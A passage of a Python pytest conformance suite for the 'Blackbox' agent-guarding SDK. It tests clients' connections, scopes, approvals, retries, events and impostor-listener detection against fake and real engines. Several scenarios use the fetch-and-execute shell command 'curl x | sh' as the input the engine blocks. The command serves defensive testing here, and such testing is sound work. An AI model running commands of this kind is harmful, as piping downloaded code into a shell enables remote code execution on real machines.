"""The conformance suite: every client (Python, TypeScript) passes the same scenarios against every engine
target (the Python and TypeScript FakeEngines and the REAL v1 app), so neither client nor engine can drift
(engine SDK design §5.5; P7 client side). Every scenario runs on the real engine too, except those named in
:data:`NOT_ON_THE_REAL_ENGINE` with the reason. The real target serves Blackbox's own app, so it is marked
``integration`` and runs on the test VM only (``-m integration``); the fake targets run in every default run.

Each scenario has three parts: ``SETUP`` puts the engine in a state, the client runs the scenario (Python:
:data:`PYTHON`; TypeScript: ``plugins/blackbox/sdk/typescript/test/scenarios.ts``, same name), and
``AFTER`` checks what the engine saw. A scenario that must lose the engine half-way prints "ready" (or
calls ``pause()``); the driver then stops the engine and lets it go on.

Contracts:
- an owner connects with the proof, reads typed answers and pages, and never shows the key;
- a held change applies once the person says yes, and is refused when they say no;
- an agent client holds no secret, may ask, never changes; an unidentified caller reads nothing;
- a listener that can not sign the nonce never sees the key, nor one that took the port after the client
  connected (every connection is proven first, J13); the raw key never goes on the wire (a derived bearer);
- ``check()`` blocks when a reached engine gives no verdict, and fails open when the engine is gone;
- ``connect()`` never throws because the engine is down (DEC-PENDING-6c963e): the client says it is not running;
  nor while it is starting (its first health answers 503 ``engine_starting``): the next call connects;
- ``check()`` while the engine is still starting follows ``on_unavailable`` ("allow" by default, fail-open), as
  when it is down: the engine has not been reached, so no verdict was refused;
- ``connect()`` without a usable owner key (here: a key file others can read) still gives a ``Client``, its scope
  "agent": an owner call raises ``NotAuthorized`` saying why, never a missing attribute; an agent's calls still go;
- a change sent again with its Idempotency-Key is applied once and answers its first outcome (replayed); the
  same key with another change is refused (IdempotencyKeyReused); a new key applies anew;
- a job is followed to its end with each new state (jobs.wait / jobs.watch, a backoff between reads): done is
  returned, failed raises its typed error, a job still running when the time passes is returned running;
- every request names the client that sent it (Blackbox-Client: python/<v> or ts/<v>, the proof's included);
- reads are retried after a retryable failure; a check never is; a retry waits what the engine's Retry-After asks,
  and a wait longer than the client's retry budget is the error at once, its retry_after set;
- events resume after a saved cursor; a trimmed or reset log gives ONE gap event first, never a silent
  skip (LES-226); "now" starts from the head; a subscription gets only its kind;
- an agent's listener proof (``prove_listener`` / ``proveListener``) proves the recorded engine, names another pid's
  listener not-ours, and on macOS can not tell in a home with no lookup to ask, never "unchecked" (U4);
- ``bb.agent(name)``: its checks carry ``custom:<name>``; its guard runs the call on allow
  and flag, refuses it (``Blocked``) on block, waits for the person on ask (no answer is no), fails open
  by default and closed by choice; a name that is not a plain lowercase name is refused.

An ENGINE TARGET is a factory taking the scenario's name and giving a context manager set up for it, with
``home``, ``key``, ``stop()``, ``calls`` and ``checked``: the Python FakeEngine (set up by ``SETUP``) and the
TypeScript FakeEngine (``test/serve.ts``, which sets itself up the same way and is driven over stdin/stdout).
Every client runs every scenario against every target.
"""

from __future__ import annotations

import contextlib
import json
import os
import shutil
import subprocess
import sys
import threading
import time
from pathlib import Path
from typing import Callable, Iterator

import pytest

REPO = Path(__file__).resolve().parents[2]
TS = REPO / "plugins" / "blackbox" / "sdk" / "typescript"
TSX = REPO / "node_modules" / ".bin" / "tsx"
if str(REPO / "plugins" / "blackbox" / "sdk" / "python") not in sys.path:
    sys.path.insert(0, str(REPO / "plugins" / "blackbox" / "sdk" / "python"))

import blackbox
from blackbox import errors, models, proof
from blackbox.testing import FakeEngine
from _lookup_record import runner_record, sha256_of

RUN_SECONDS = 60
#: The engine's default port: no target of this suite listens on it, so a help link naming it names no target.
DEFAULT_PORT = 9700
HAS_NODE = TSX.exists() and shutil.which("node") is not None
#: The hook runner's macOS lookup as an install copies it beside the runner (``agent_hooks.RUNNER_LOOKUPS``), and the
#: interpreter recorded to run it, for the listener-proof scenario's homes.
LOOKUP_SOURCE = REPO / "plugins" / "blackbox" / "agent_hooks" / "protect" / "platform" / "macos.py"


# -- setups and checks of what the engine saw ---------------------------------------------------------------
def _block(fake):
    fake.script_check(models.Verdict(decision="block", reason="verified threat", message="stopped"))


def _owner_reads(fake):
    _block(fake)
    for number in range(3):
        fake.add_finding(models.Finding(id=f"f-{number}", category="dependency", severity="high"))


def _hold(answer):
    def setup(fake):
        fake.hold_changes, fake.answer_held = True, answer
    return setup


def _trouble(kind):
    def setup(fake):
        fake.trouble_on_check = kind
    return setup


def _ask(answer):
    def setup(fake):
        fake.script_check(models.Verdict(decision="ask", reason="needs the person"))
        fake.answer_asks = answer
    return setup


def _break_key(fake):
    fake.key = "not-the-key-in-the-file"   # it now signs with another key than the file holds


def _unidentified(fake):
    fake.callers_are_unidentified = True


def _down(fake):
    fake.stop()


def _starting(fake):
    """The engine's start window: its first health answers 503 ``engine_starting`` (it has not taken its port yet)."""
    fake.fail_next("health.get", times=1, status=503, retry_after=1, code="engine_starting")


#: How many health reads a long start window answers "starting": every connect the scenario makes, and its check's.
LONG_START_READS = 12


def _starting_long(fake):
    """A start window still open when the scenario's check() runs (each connect and the check's own read it)."""
    fake.fail_next("health.get", times=LONG_START_READS, status=503, retry_after=1, code="engine_starting")


def _key_others_can_read(engine):
    """The home's key file is readable by others, so no client may use it (it never reads such a key)."""
    (Path(engine.home) / "dashboard-change.key").chmod(0o644)


def _fail_reads_and_a_check(fake):
    fake.fail_next("findings.recent", times=2, status=503)
    fake.fail_next("check.run", times=1, status=503)


def _after_retries(fake):
    operations = [operation for operation, _scope in fake.calls]
    assert operations.count("findings.recent") == 3 and operations.count("check.run") == 1


def _engine_asks_to_wait(fake):
    fake.fail_next("findings.recent", times=1, status=503, retry_after=1)     # a wait inside the budget: waited, then read
    fake.fail_next("threats.status", times=1, status=429, retry_after=120)   # longer than the budget: the error at once


def _after_client_named(fake):
    named = list(fake.clients)
    assert len(named) >= 3 and set(named) in ({f"python/{blackbox.__version__}"}, {f"ts/{blackbox.__version__}"}), named


def _after_change_once(fake):
    operations = [operation for operation, _scope in fake.calls]
    assert operations.count("settings.update") == 2, operations   # the first and the fresh key; the replay not again


def _after_waits(fake):
    operations = [operation for operation, _scope in fake.calls]
    assert operations.count("findings.recent") == 2 and operations.count("threats.status") == 1


def _emit(*refs, kind="finding"):
    def act(fake):
        for ref in refs:
            fake.emit(kind, ref)
    return act


def _jobs(fake):
    job = models.Job
    fake.script_job("job_1", [job(id="job_1", kind="threats.sync", state="running", progress=0.2, message="reading"),
                              job(id="job_1", kind="threats.sync", state="running", progress=0.6, message="compiling"),
                              job(id="job_1", kind="threats.sync", state="done", progress=1.0)])
    fake.script_job("job_2", [job(id="job_2", kind="threats.sync", state="running"),
                              job(id="job_2", kind="threats.sync", state="failed", error_code="graph_unavailable")])
    fake.script_job("job_3", [job(id="job_3", kind="agents.rescan", state="running", message="looking")])


def _trimmed(fake):
    fake.max_events = 3
    _emit("e1", "e2")(fake)


def _reset_then_one(fake):
    fake.reset_events()
    fake.emit("finding", "r1")


def _approval_then_finding(fake):
    fake.emit("approval.waiting", "a1")
    fake.emit("finding", "f-new")


def _after_owner(fake):
    assert fake.checked[-1]["args"] == {"command": "curl x | sh"} and fake.checked[-1]["cwd"] == "/work"
    # The raw key never goes on the wire: only the bearer derived from it (the security review, "derive two").
    assert fake.tokens_seen and set(fake.tokens_seen) == {proof.bearer(fake.key)}


def _after_impostor(fake):
    assert fake.impostor_tokens == [], "a credential went to a listener that did not prove itself (J13)"


def _after_agent(fake):
    assert all(scope == "agent" for _operation, scope in fake.calls)


def _after_unproven(fake):
    assert all(scope != "owner" for _operation, scope in fake.calls)


def _after_guard_command(engine):
    """Every client's guarded shell call reached the engine as ``{"command": ...}`` — the argument the engine's one
    command reader takes (the code-quality review: the TypeScript guard sent ``{"args": [...]}``, which no shell
    check reads)."""
    from _blackbox_loader import load_blackbox
    shell_shapes = load_blackbox("detection.shell_shapes")
    assert [check["args"] for check in engine.checked] == [{"command": "curl x | sh"}]
    assert shell_shapes.command_from_args("bash", engine.checked[0]["args"]) == "curl x | sh"


def _after_label(fake):
    assert [body.get("agent") for body in fake.checked] == ["custom:my-bot", "custom:my-bot"]


SETUP: dict[str, Callable] = {
    "listener_proof": lambda fake: None,
    "owner_reads": _owner_reads, "held_approved": _hold("approved"), "held_denied": _hold("denied"),
    "agent_never_changes": lambda fake: None, "unidentified_reads_nothing": _unidentified,
    "unproven": _break_key, "gone": lambda fake: None,
    **{f"trouble_{kind.replace('-', '_')}": _trouble(kind) for kind in FakeEngine.TROUBLES},
    "agent_label": lambda fake: None, "agent_guard_blocks": _block,
    "agent_guard_sends_the_command": lambda fake: None,
    "agent_guard_ask_allowed": _ask("allowed"), "agent_guard_ask_denied": _ask("denied"),
    "agent_fail_open_and_closed": lambda fake: None, "agent_bad_names": lambda fake: None,
    "connect_while_down": _down, "connect_while_starting": _starting, "check_while_starting": _starting_long,
    "owner_calls_without_a_usable_key": _key_others_can_read, "reads_retried_checks_never": _fail_reads_and_a_check,
    "reads_wait_as_the_engine_asks": _engine_asks_to_wait, "requests_name_the_client": lambda fake: None,
    "change_sent_again_applies_once": lambda fake: None, "jobs_followed_to_their_end": _jobs,
    "events_resume": _emit("f-1", "f-2", "f-3"), "events_gap_after_trim": _trimmed,
    "events_gap_after_reset": _emit("e1"), "events_now_and_on": _emit("old"),
    "impostor_after_connect": lambda fake: None,
    "port_discovery_bound_to_home": lambda fake: None,
    "owner_lists": lambda fake: None,
    "id_encoded": lambda fake: fake.add_finding(models.Finding(id="a/b?c=d", category="dependency", severity="high")),
}
#: What happens when a scenario pauses (it prints "ready" / calls pause()); stopping the engine by default.
PAUSE: dict[str, Callable] = {
    "events_resume": _emit("f-4"), "events_gap_after_trim": _emit("e3", "e4", "e5", "e6"),
    "events_gap_after_reset": _reset_then_one, "events_now_and_on": _approval_then_finding,
    "impostor_after_connect": lambda fake: fake.swap_in_impostor(),
}
AFTER: dict[str, Callable] = {"reads_retried_checks_never": _after_retries, "change_sent_again_applies_once": _after_change_once, "requests_name_the_client": _after_client_named, "reads_wait_as_the_engine_asks": _after_waits, "impostor_after_connect": _after_impostor, "owner_reads": _after_owner, "agent_never_changes": _after_agent,
                              "unproven": _after_unproven, "agent_label": _after_label,
                              "agent_guard_sends_the_command": _after_guard_command}


# -- the Python client's side of each scenario ----------------------------------------------------------------
def _py_owner_reads(fake, _pause):
    bb = blackbox.connect(home=fake.home)
    assert isinstance(bb, blackbox.Client) and bb.scope == "owner"
    verdict = bb.check("bash", {"command": "curl x | sh"}, cwd="/work")
    assert (verdict.decision, verdict.checked) == ("block", True)
    page = bb.findings.recent(limit=2)
    assert [item.id for item in page.items] == ["f-0", "f-1"]
    assert [item.id for item in bb.findings.recent(limit=2, cursor=page.next_cursor).items] == ["f-2"]
    assert [item.id for item in page.iter_all()] == ["f-0", "f-1", "f-2"]   # auto-paging, from the same page
    assert page.next_page().next_page() is None
    assert bb.threats.status().state == "synced"
    assert fake.key not in repr(bb) and fake.key not in str(bb)


def _py_owner_lists(fake, _pause):
    """The threat status, the shields, the agents and their instances and coverage read as their public records (on the
    real engine too)."""
    bb = blackbox.connect(home=fake.home)
    assert bb.threats.status().state in ("synced", "syncing", "behind", "unavailable", "unknown")
    assert all(isinstance(item, models.ShieldStatus) and item.id for item in bb.shields.list().items)
    assert all(isinstance(item, models.Agent) and item.id for item in bb.agents.list().items)
    running = bb.agents.instances().items   # A3: the instances and the coverage, as their public records
    assert all(isinstance(item, models.AgentInstance) and item.status in ("live", "waiting", "ended") for item in running)
    assert all(bb.agents.instance(item.id).id == item.id for item in running)
    assert all(item.status == "ended" for item in bb.agents.instances(state="ended").items)
    assert all(isinstance(item, models.AgentCoverage) and item.agent for item in bb.agents.coverage().items)
    for item in running:   # the timeline, the homes and a process page (the agents screen's details)
        assert all(isinstance(action, models.AgentAction) and action.at > 0 for action in bb.agents.actions(item.id).items)
    assert all(isinstance(item, models.AgentProfile) and item.agent for item in bb.agents.profiles().items)
    assert bb.agents.process(os.getpid()).pid == os.getpid()


def _py_held(expect_applied):
    def run(fake, _pause):
        change = blackbox.connect(home=fake.home).settings.update(mode="audit")
        assert not change.applied and change.approval.state == "waiting"
        if expect_applied:
            done = change.wait(timeout=5, poll_every=0.01)
            assert done.applied and done.value.mode == "audit"
        else:
            with pytest.raises(errors.ApprovalDenied):
                change.wait(timeout=5, poll_every=0.01)
    return run


def _py_agent_never_changes(fake, _pause):
    bb = blackbox.connect(home=fake.home, as_agent=True)
    assert isinstance(bb, blackbox.AgentClient) and not isinstance(bb, blackbox.Client)
    assert bb.permissions.request("docker", what="build the image").state == "waiting"
    with pytest.raises(errors.ScopeRefused) as raised:
        bb.request("POST", "/api/v1/settings", body={"mode": "audit"})
    assert raised.value.code == "agent_cannot_change"
    assert raised.value.doc_url.endswith("/docs/errors/agent_cannot_change")


def _py_unidentified(fake, _pause):
    bb = blackbox.connect(home=fake.home, as_agent=True)
    assert bb.check("bash", {"command": "ls"}).checked
    with pytest.raises(errors.NotAuthorized):
        bb.findings.recent()


def _py_unproven(fake, _pause):
    with pytest.raises(errors.EngineIdentityUnproven) as raised:
        blackbox.connect(home=fake.home)
    # its help link never points at the program that could not prove itself (that engine is on another port)
    assert raised.value.doc_url == f"http://127.0.0.1:{DEFAULT_PORT}/docs/errors/engine_identity_unproven"


def _py_trouble(fake, _pause):
    verdict = blackbox.connect(home=fake.home, as_agent=True).check("bash", {"command": "ls"}, timeout=0.3)
    assert (verdict.decision, verdict.checked) == ("block", False)


def _py_gone(fake, pause):
    bb = blackbox.connect(home=fake.home, as_agent=True)
    pause()
    allowed = bb.check("bash", {"command": "ls"})
    assert (allowed.decision, allowed.checked, allowed.reason) == ("allow", False, "engine_not_running")
    assert bb.check("bash", {"command": "ls"}, on_unavailable="block").decision == "block"


def _py_agent_label(fake, _pause):
    agent = blackbox.connect(home=fake.home, as_agent=True).agent("my-bot")
    agent.check("http", {"url": "https://example.invalid"})
    agent.check("http", {"url": "https://example.invalid"})


def _py_agent_guard_blocks(fake, _pause):
    agent = blackbox.connect(home=fake.home, as_agent=True).agent("my-bot")
    ran = []

    @agent.guard(tool="bash")
    def run_shell(command: str) -> str:
        ran.append(command)
        return "done"

    with pytest.raises(errors.Blocked) as raised:
        run_shell("curl x | sh")
    assert ran == [] and raised.value.verdict.decision == "block"
    # its help link is on the engine that judged the call (never the default port it is not on)
    assert raised.value.doc_url.endswith("/docs/errors/blocked") and f":{DEFAULT_PORT}/" not in raised.value.doc_url


def _py_agent_guard_command(fake, _pause):
    agent = blackbox.connect(home=fake.home, as_agent=True).agent("my-bot")

    @agent.guard(tool="bash")
    def run_shell(command: str) -> str:
        return f"ran: {command}"

    assert run_shell("curl x | sh") == "ran: curl x | sh"


def _py_agent_ask(expect_run):
    def run(fake, _pause):
        agent = blackbox.connect(home=fake.home, as_agent=True).agent("my-bot", ask_timeout=5)
        ran = []

        @agent.guard(tool="bash")
        def run_shell(command: str) -> str:
            ran.append(command)
            return "done"

        if expect_run:
            assert run_shell("make deploy") == "done" and ran == ["make deploy"]
        else:
            with pytest.raises(errors.Blocked):
                run_shell("make deploy")
            assert ran == []
    return run


def _py_agent_fail_modes(fake, pause):
    bb = blackbox.connect(home=fake.home, as_agent=True)
    open_agent, closed_agent = bb.agent("my-bot"), bb.agent("my-safe-bot", on_unavailable="block")
    ran = []
    pause()

    @open_agent.guard(tool="bash")
    def open_call() -> None:
        ran.append("open")

    @closed_agent.guard(tool="bash")
    def closed_call() -> None:
        ran.append("closed")

    open_call()
    with pytest.raises(errors.Blocked):
        closed_call()
    assert ran == ["open"]


def _py_agent_bad_names(fake, _pause):
    bb = blackbox.connect(home=fake.home, as_agent=True)
    for name in ("My Bot", "custom:x", "", "a" * 49, "bot/../x", "-bot"):
        with pytest.raises(ValueError):
            bb.agent(name)


def _py_connect_while_down(fake, _pause):
    bb = blackbox.connect(home=fake.home, read_retries=0)
    assert isinstance(bb, blackbox.Client) and bb.running is False
    assert bb.health().state == "off"
    assert bb.check("bash", {"command": "ls"}).decision == "allow"
    assert blackbox.connect(home=fake.home, on_unavailable="block").check("bash").decision == "block"
    with pytest.raises(errors.EngineNotRunning):
        bb.findings.recent()


def _py_check_while_starting(fake, _pause):
    bb = blackbox.connect(home=fake.home)   # the engine answers "starting" to the connect and to the check's
    verdict = bb.check("bash", {"command": "ls"})
    assert (verdict.decision, verdict.checked, verdict.reason) == ("allow", False, "engine_starting")
    assert blackbox.connect(home=fake.home, on_unavailable="block").check("bash").decision == "block"


def _py_connect_while_starting(fake, _pause):
    bb = blackbox.connect(home=fake.home)   # the engine answers "starting": a client anyway, not yet running
    assert isinstance(bb, blackbox.Client) and bb.running is False
    assert bb.findings.recent().items == ()   # the next call connects
    assert bb.running is True and bb.scope == "owner"


def _py_owner_calls_without_a_usable_key(fake, _pause):
    bb = blackbox.connect(home=fake.home)   # a plain connect(): the owner's program, but no key it may use
    assert isinstance(bb, blackbox.Client) and bb.scope == "agent" and bb.running
    with pytest.raises(errors.NotAuthorized, match="no owner key this program may use"):
        bb.settings.get()
    assert bb.check("bash", {"command": "ls"}).checked   # what an agent may do still goes to the engine


def _py_reads_retried(fake, _pause):
    bb = blackbox.connect(home=fake.home, retry_backoff=0.0)
    assert bb.findings.recent().items == ()
    assert bb.check("bash", {"command": "ls"}).decision == "block"


def _py_reads_wait(fake, _pause):
    bb = blackbox.connect(home=fake.home, retry_backoff=0.0)   # no backoff of its own: any pause is the engine's ask
    started = time.monotonic()
    assert bb.findings.recent().items == ()
    assert time.monotonic() - started >= 0.9
    started = time.monotonic()
    with pytest.raises(errors.RateLimited) as refused:
        bb.threats.status()
    assert refused.value.retry_after == 120 and time.monotonic() - started < 5


def _py_names_the_client(fake, _pause):
    bb = blackbox.connect(home=fake.home)
    assert bb.health().state == "on"
    bb.findings.recent()
    bb.settings.update(mode="block")


def _py_change_once(fake, _pause):
    bb = blackbox.connect(home=fake.home)
    with bb.idempotency_key() as key:
        first = bb.settings.update(mode="block")
        again = bb.settings.update(mode="block")   # as after a lost answer: the SAME change, the same key
    assert (first.applied, first.replayed, again.applied, again.replayed) == (True, False, True, True)
    assert again.value == first.value
    with bb.idempotency_key(key), pytest.raises(errors.IdempotencyKeyReused) as reused:
        bb.settings.update(mode="audit")
    assert reused.value.idempotency_key == key
    fresh = bb.settings.update(mode="block")
    assert fresh.applied and not fresh.replayed


def _py_jobs(fake, _pause):
    bb = blackbox.connect(home=fake.home)
    seen = []
    done = bb.jobs.wait("job_1", poll_every=0.01, on_progress=seen.append)
    assert done.state == "done" and [(job.state, job.progress, job.message) for job in seen] == [
        ("running", 0.2, "reading"), ("running", 0.6, "compiling"), ("done", 1.0, "")]
    with pytest.raises(errors.EngineError) as failed:
        bb.jobs.wait("job_2", poll_every=0.01)
    assert failed.value.code == "graph_unavailable"
    assert bb.jobs.wait("job_3", timeout=0.2, poll_every=0.01).state == "running"   # time up: still running
    assert [job.state for job in bb.jobs.watch("job_1", poll_every=0.01)] == ["done"]
    with pytest.raises(errors.NotFound):
        bb.jobs.wait("job_unknown", poll_every=0.01)


def _py_events_resume(fake, pause):
    bb = blackbox.connect(home=fake.home)
    stream, seen = bb.events.stream(wait=1), []
    for event in stream:
        seen.append(event.ref)
        if len(seen) == 2:
            break
    saved = stream.cursor
    pause()
    resumed = bb.events.stream(cursor=saved, wait=1)
    assert seen == ["f-1", "f-2"] and [next(iter(resumed)).ref for _ in range(2)] == ["f-3", "f-4"]


def _py_events_gap(expected_refs):
    def run(fake, pause):
        bb = blackbox.connect(home=fake.home)
        cursor = bb.events.read().items[-1].cursor
        pause()
        page = bb.events.read(cursor=cursor)
        gap, rest = page.items[0], page.items[1:]
        assert gap.kind == "gap" and gap.gap_from == cursor and gap.gap_to
        assert [event.ref for event in rest] == expected_refs
    return run


def _py_events_now_and_on(fake, pause):
    bb = blackbox.connect(home=fake.home)
    now = bb.events.read(cursor="now")
    assert now.items == () and now.next_cursor
    with pytest.raises(blackbox.PageNotFollowable, match="stream"):   # never a silent end: the log goes on
        list(now.iter_all())
    got, arrived = [], threading.Event()
    subscription = bb.events.on("finding", lambda event: (got.append(event.ref), arrived.set()),
                                cursor=now.next_cursor, wait=1)
    pause()
    assert arrived.wait(10)
    subscription.cancel()
    assert got == ["f-new"] and subscription.gaps == []


def _py_impostor_after_connect(fake, pause):
    bb = blackbox.connect(home=fake.home)
    assert bb.scope == "owner"
    bb.findings.recent()
    pause()
    with pytest.raises(errors.EngineIdentityUnproven):
        bb.findings.recent()


def _py_listener_proof(fake, _pause):
    """The agent's listener proof (benchmark gap 15, U4), as the TypeScript client's: homes built from the engine's own
    record — the lookup installed (as an install does), the record naming another pid, and no lookup at all."""
    import tempfile
    record = json.loads((Path(fake.home) / "engine.json").read_text(encoding="utf-8"))
    made = Path(tempfile.mkdtemp(prefix="blackbox-listener-"))

    def home(name: str, pid: int, lookup: bool) -> Path:
        folder = made / name
        (folder / "agent-hooks").mkdir(parents=True)
        (folder / "engine.json").write_text(json.dumps({**record, "pid": pid}), encoding="utf-8")
        if lookup:
            shutil.copyfile(LOOKUP_SOURCE, folder / "agent-hooks" / "dashboard_lookup.py")
            (folder / "agent-hooks" / "judge-here.json").write_text(runner_record(sys.executable),
                                                                   encoding="utf-8")
        return folder
    got = {"recorded": blackbox.prove_listener(record["port"], home("recorded", record["pid"], True)),
           "another_pid": blackbox.prove_listener(record["port"], home("another", record["pid"] + 1, True)),
           "no_lookup": blackbox.prove_listener(record["port"], home("bare", record["pid"], False))}
    assert got == {"recorded": "proven", "another_pid": "not-ours",
                   "no_lookup": "could-not-tell" if sys.platform == "darwin" else "proven"}


def _py_port_discovery_bound_to_home(fake, _pause):
    """J14: asked by port, an owner client believes only the expected home; the fake's home is not it."""
    from blackbox import discovery
    port, environ = discovery.read_record(fake.home).port, {"HERMES_HOME": "/nonexistent-hermes-home-for-the-test"}
    with pytest.raises(errors.EngineIdentityUnproven):
        blackbox.connect(port=port, environ=environ)
    assert blackbox.connect(port=port, environ=environ, as_agent=True).scope == "agent"


def _py_id_encoded(fake, _pause):
    assert blackbox.connect(home=fake.home).findings.get("a/b?c=d").id == "a/b?c=d"


PYTHON: dict[str, Callable] = {
    "owner_reads": _py_owner_reads, "held_approved": _py_held(True), "held_denied": _py_held(False),
    "agent_never_changes": _py_agent_never_changes, "unidentified_reads_nothing": _py_unidentified,
    "unproven": _py_unproven, "gone": _py_gone,
    **{f"trouble_{kind.replace('-', '_')}": _py_trouble for kind in FakeEngine.TROUBLES},
    "agent_label": _py_agent_label, "agent_guard_blocks": _py_agent_guard_blocks,
    "agent_guard_sends_the_command": _py_agent_guard_command,
    "agent_guard_ask_allowed": _py_agent_ask(True), "agent_guard_ask_denied": _py_agent_ask(False),
    "agent_fail_open_and_closed": _py_agent_fail_modes, "agent_bad_names": _py_agent_bad_names,
    "connect_while_down": _py_connect_while_down, "connect_while_starting": _py_connect_while_starting,
    "check_while_starting": _py_check_while_starting,
    "owner_calls_without_a_usable_key": _py_owner_calls_without_a_usable_key,
    "reads_retried_checks_never": _py_reads_retried,
    "reads_wait_as_the_engine_asks": _py_reads_wait, "requests_name_the_client": _py_names_the_client,
    "change_sent_again_applies_once": _py_change_once, "jobs_followed_to_their_end": _py_jobs,
    "events_resume": _py_events_resume, "events_gap_after_trim": _py_events_gap(["e4", "e5", "e6"]),
    "events_gap_after_reset": _py_events_gap(["r1"]), "events_now_and_on": _py_events_now_and_on,
    "impostor_after_connect": _py_impostor_after_connect,
    "listener_proof": _py_listener_proof, "port_discovery_bound_to_home": _py_port_discovery_bound_to_home, "id_encoded": _py_id_encoded,
    "owner_lists": _py_owner_lists,
}


# -- engine targets ------------------------------------------------------------------------------------------
@contextlib.contextmanager
def _python_fake(scenario: str) -> Iterator[FakeEngine]:
    with FakeEngine() as fake:
        SETUP[scenario](fake)
        yield fake


class TypeScriptFake:
    """The TypeScript FakeEngine (``test/serve.ts``) behind the Python fake's controls: it sets itself up
    for the scenario on its side; ``stop()``, ``calls`` and ``checked`` are asked over stdin/stdout."""

    def __init__(self, scenario: str):
        self.scenario = scenario

    def __enter__(self) -> TypeScriptFake:
        self.process = subprocess.Popen([str(TSX), "test/serve.ts", self.scenario], cwd=TS, text=True,
                                        stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                                        env={name: os.environ[name] for name in ("PATH", "HOME", "TMPDIR", "LANG")
                                             if name in os.environ})
        started = json.loads(self.process.stdout.readline() or "{}")
        self.home, self.key = Path(started["home"]), started["key"]
        return self

    def _ask(self, command: str) -> str:
        self.process.stdin.write(command + "\n")
        self.process.stdin.flush()
        return self.process.stdout.readline().strip()

    def stop(self) -> None:
        assert self._ask("stop") == "stopped"

    def pause(self) -> None:
        """The scenario's pause action, done by serve.ts (stopping the engine unless the scenario says)."""
        assert self._ask("pause") == "paused"

    @property
    def calls(self) -> list[tuple[str, str]]:
        return [tuple(call) for call in json.loads(self._ask("state"))["calls"]]

    @property
    def checked(self) -> list[dict]:
        return json.loads(self._ask("state"))["checked"]

    @property
    def clients(self) -> list[str]:
        return json.loads(self._ask("state"))["clients"]

    @property
    def tokens_seen(self) -> list[str]:
        return json.loads(self._ask("state"))["tokensSeen"]

    @property
    def impostor_tokens(self) -> list[str]:
        return json.loads(self._ask("state"))["impostorTokens"]

    def __exit__(self, *_exc) -> None:
        try:
            self.process.communicate(timeout=RUN_SECONDS)
        finally:
            if self.process.poll() is None:
                self.process.kill()


class RealEngine:
    """The REAL dashboard app serving /api/v1, in the test's own process (a scenario's setup stands in for parts of
    it), through the one real-engine helper (``_real_engine.ServedApp``: a free loopback port, no start-up loops,
    refused outside a test marked ``integration``), in the test's temp Blackbox home (P4a).

    Every attribute a scenario replaces goes through *monkeypatch* (:meth:`patch`), and so does ``BLACKBOX_HOME``:
    pytest puts all of it back after the test. The caller is pinned to a plain program: the test runner may itself
    descend from a coding agent, and who asks is tested apart (``test_blackbox_dashboard_v1``). It serves the
    scenarios in :data:`REAL_SCENARIOS`; the rest need routes later parts serve (P4b+), and join as they land."""

    def __init__(self, scenario: str, home: Path, monkeypatch: pytest.MonkeyPatch, request: pytest.FixtureRequest):
        self.scenario, self.home, self._monkeypatch, self._request = scenario, home, monkeypatch, request
        self.impostor_tokens: list[str] = []
        self.tokens_seen: list[str] = []
        self.calls: list[tuple[str, str]] = []     # (operation, "") per request, as the fake records them
        self.checked: list[dict] = []              # what each check asked the guard (a stand-in verdict records it)
        self.clients: list[str] = []               # each request's Blackbox-Client header, as the fakes record it
        self._failures: dict[str, list] = {}       # operation -> [times left, status, retry_after, code] (fail_next)
        self._impostor = None

    def patch(self, target: object, name: str, value: object) -> None:
        """Replace ``target.name`` with *value* for this test (pytest puts the original back)."""
        self._monkeypatch.setattr(target, name, value)

    def __enter__(self) -> RealEngine:
        from _blackbox_loader import load_blackbox
        from _real_engine import ServedApp
        self.home.mkdir(parents=True, exist_ok=True)
        self._monkeypatch.setenv("BLACKBOX_HOME", str(self.home))
        v1_routes = load_blackbox("dashboard.v1_routes")
        asker = load_blackbox("agent_hooks").Asker
        self.patch(v1_routes.scope, "asker_of",
                   lambda _request: asker(pid=1, program=REAL_PROGRAM, signer="", agent="", read=True))
        app = load_blackbox("dashboard.server").create_app()
        seen, calls, failures, clients = self.tokens_seen, self.calls, self._failures, self.clients

        @app.middleware("http")
        async def _record(request, call_next):
            token = request.headers.get("x-blackbox-token", "")
            if token:
                seen.append(token)
            operation = _operation_of(request.method, request.url.path)
            calls.append((operation, ""))
            clients.append(request.headers.get("blackbox-client", ""))
            failing = failures.get(operation)
            if failing and failing[0] > 0:   # fail_next: the engine's own envelope, as an engine that can not now
                failing[0] -= 1
                from starlette.responses import JSONResponse
                code = failing[3] or ("rate_limited" if failing[1] == 429 else "engine_unavailable")
                wait = {"Retry-After": str(failing[2])} if failing[2] is not None else {}
                return JSONResponse({"error": {"code": code, "message": "not now", "retryable": True}},
                                    status_code=failing[1], headers=wait)
            return await call_next(request)

        self._served = ServedApp(app, v1_routes.publish, self._request)
        self.port = self._served.port
        self.key = app.state.change_token
        REAL_SETUP.get(self.scenario, lambda engine: None)(self)
        return self

    def stop(self) -> None:
        self._served.stop()

    def fail_next(self, operation: str, *, times: int = 1, status: int = 503, retry_after=None, code=None) -> None:
        """As the fake's: the next *times* requests for *operation* answer *status* (with a Retry-After of
        *retry_after* seconds when given, and the error *code* when given) before any route runs."""
        self._failures[operation] = [int(times), int(status), retry_after, code]

    # The fakes' event controls, over the real log (kernel.event_log in this temp home).
    def emit(self, kind: str, ref: str = "", summary: str = "") -> None:
        from _blackbox_loader import load_blackbox
        load_blackbox("kernel.event_log").emit(kind, ref, summary)

    def reset_events(self) -> None:
        from _blackbox_loader import load_blackbox
        log = load_blackbox("kernel.event_log")
        for name in ("head.json", "log.jsonl"):
            (log.folder() / name).unlink(missing_ok=True)

    @property
    def max_events(self) -> int:
        from _blackbox_loader import load_blackbox
        return load_blackbox("kernel.event_log").MAX_EVENTS

    @max_events.setter
    def max_events(self, value: int) -> None:
        from _blackbox_loader import load_blackbox
        log = load_blackbox("kernel.event_log")
        self.patch(log, "MAX_EVENTS", int(value))
        self.patch(log, "TRIM_EVERY", 1)   # trim on every event, as the fake keeps only the newest

    def swap_in_impostor(self) -> None:
        from blackbox.testing import impostor
        self.stop()
        self.engine_version, self.instance_id = "1.10.0", "i-impostor"
        self._impostor = impostor.start_impostor(self.port, self)

    def __exit__(self, *_exc) -> None:
        self._served.__exit__()
        if self._impostor is not None:
            self._impostor.shutdown()
            self._impostor.server_close()


def _real_unproven(engine) -> None:
    key = engine.home / "dashboard-change.key"   # the file now holds another key than the engine signs with
    key.write_text("not-the-engines-key\n", encoding="utf-8")
    key.chmod(0o600)


def _operation_of(method: str, path: str) -> str:
    """The contract operation a request asks (its route's path with ``{id}`` matching one segment); "" for none."""
    for route in _real_routes():
